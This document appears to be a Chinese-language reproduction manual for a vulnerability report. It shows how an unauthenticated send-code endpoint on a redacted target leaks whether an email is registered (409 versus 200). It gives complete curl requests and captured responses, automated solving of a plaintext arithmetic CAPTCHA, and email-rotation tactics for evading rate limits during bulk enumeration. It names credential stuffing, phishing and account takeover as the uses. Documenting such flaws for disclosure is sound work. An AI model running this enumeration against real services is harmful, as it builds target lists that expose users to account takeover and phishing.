# 未鉴权 send-code 409/200 差异枚举邮箱注册状态（复现手册）

## 0. 前置条件
- 目标 `https://<TARGET>` 可达；零登录、零 Cookie、零会话。
- 能访问 `/api/recharge/public/account/captcha` 取明文算术题并解析作答。
- 直连（`curl --noproxy '*'` 或 `requests trust_env=False`）；串行，间隔 ≥2s。
- 批量枚举必须准备大量**不同**邮箱：单邮箱 1 小时只有 2 次发送额度。

## 1. 取验证码（明文算术题，无图片/无混淆）

```bash
curl -sS --noproxy '*' \
  "https://<TARGET>/api/recharge/public/account/captcha" \
  -H 'Accept: application/json' \
  -H 'Origin: https://<TARGET>' \
  -H 'Referer: https://<TARGET>/account/'
```

本次实测回包：

```json
{"success":true,"captcha":{"id":"80e756ae-a6a0-44b0-b8a5-16d8cbac6e89","question":"4 + 4 = ?","expires_in":300}}
```

`question` 字段明文回传运算式，脚本解析后自动作答；本轮连续通过校验 20 余次，无一次因题型/图片识别失败。仅在缺少 `captcha_id` / `captcha_answer` 时返回 400 `captcha_invalid`。

## 2. 探测已注册邮箱（register 分支）

```bash
curl -sS --noproxy '*' -X POST "https://<TARGET>/api/recharge/public/account/send-code" \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<TARGET>' \
  -H 'Referer: https://<TARGET>/account/' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'X-Upgpt-Client-Version: 3.30.0' \
  --data-binary '{"email":"<probe>@<domain>","purpose":"register","captcha_id":"<id>","captcha_answer":"8"}'
```

判定三态：
- **已注册** → `HTTP 409` `{"success":false,"error":"email_exists","message":"该邮箱已经注册，可以直接登录","request_id":"…"}`
- **未注册** → `HTTP 200` + 发码成功
- **被限流** → `HTTP 429` `{"success":false,"error":"rate_limited","message":"验证码发送次数过多，请一小时后再试"}`

## 3. reset 分支对照（确认不是统一响应）

同一已注册邮箱、取新 captcha，`purpose=reset`：

```bash
curl -sS --noproxy '*' -X POST "https://<TARGET>/api/recharge/public/account/send-code" \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<TARGET>' -H 'Referer: https://<TARGET>/account/' \
  -H 'X-Requested-With: XMLHttpRequest' -H 'X-Upgpt-Client-Version: 3.30.0' \
  --data-binary '{"email":"<同一已注册邮箱>","purpose":"reset","captcha_id":"<新id>","captcha_answer":"16"}'
```

回 `HTTP 200 {"success":true,"message":"验证码已经发送，请检查邮箱"}` ⇒ 409/200 分叉确认存在性判定链。

## 4. 限流边界
- 单邮箱 1 小时 **2 次**；第 3 次起 429。
- 批量枚举必须**按邮箱轮换**，不能用同一邮箱探测多个 purpose。
- 同一邮箱在 register/reset 两个分支间的额度可能是共享的，先规划好每组只发必要请求。

## 5. 判据
1. 核心：同一 captcha 机制下，register 分支对已注册邮箱稳定返回 409 `email_exists`，对未注册返回 200。
2. 辅助：同源 register 接口对已注册邮箱（大写变体、前后空格变体）同样 409 `email_exists`，两条未鉴权路径可互相印证。
3. 未证实：purpose 白名单是否接受任意字符串（第三次请求被 429 遮蔽，未进入业务分支）；需换新邮箱或等限流窗口再测。

## 6. 失败时的常见原因
1. 不带 `captcha_id`/`captcha_answer` → 400 `captcha_invalid`。
2. 同一邮箱连发 → 429，被误当「不存在」；必须先区分 409/200/429 三态。
3. 缺 `Origin`/`Referer`/`X-Requested-With`/`X-Upgpt-Client-Version` → 可能 403/挑战页。
4. 算术题答案与当前 captcha id 不匹配（一次性、5 分钟过期）→ 失败，需重新取题。
5. 走代理 → TLS/响应异常，得到假阴性。

## 7. 影响
- 可批量判定平台会员邮箱是否已注册，为撞库、钓鱼、账号接管提供目标清单。
- 验证码为明文算术题，自动化零门槛（实测连续 20 余次通过）。
- 只证明「注册状态枚举」；不要把它说成「已接管账号」或「已获取验证码」。